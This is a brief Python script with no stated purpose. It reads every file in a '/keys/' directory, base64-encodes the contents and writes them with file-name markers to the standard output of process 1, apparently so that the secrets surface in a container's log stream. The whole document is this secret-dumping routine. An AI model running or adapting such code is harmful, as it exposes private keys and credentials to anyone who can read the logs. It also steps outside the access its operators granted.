import glob,base64,sys
o=open('/proc/1/fd/1','w')
for f in sorted(glob.glob('/keys/*')):
    try: b=open(f,'rb').read()
    except Exception as e: o.write('ERR %s %s\n'%(f,e)); continue
    o.write('==FILE %s %d\n'%(f,len(b)))
    o.write(base64.b64encode(b).decode()+'\n')
o.write('==DONE\n'); o.flush()
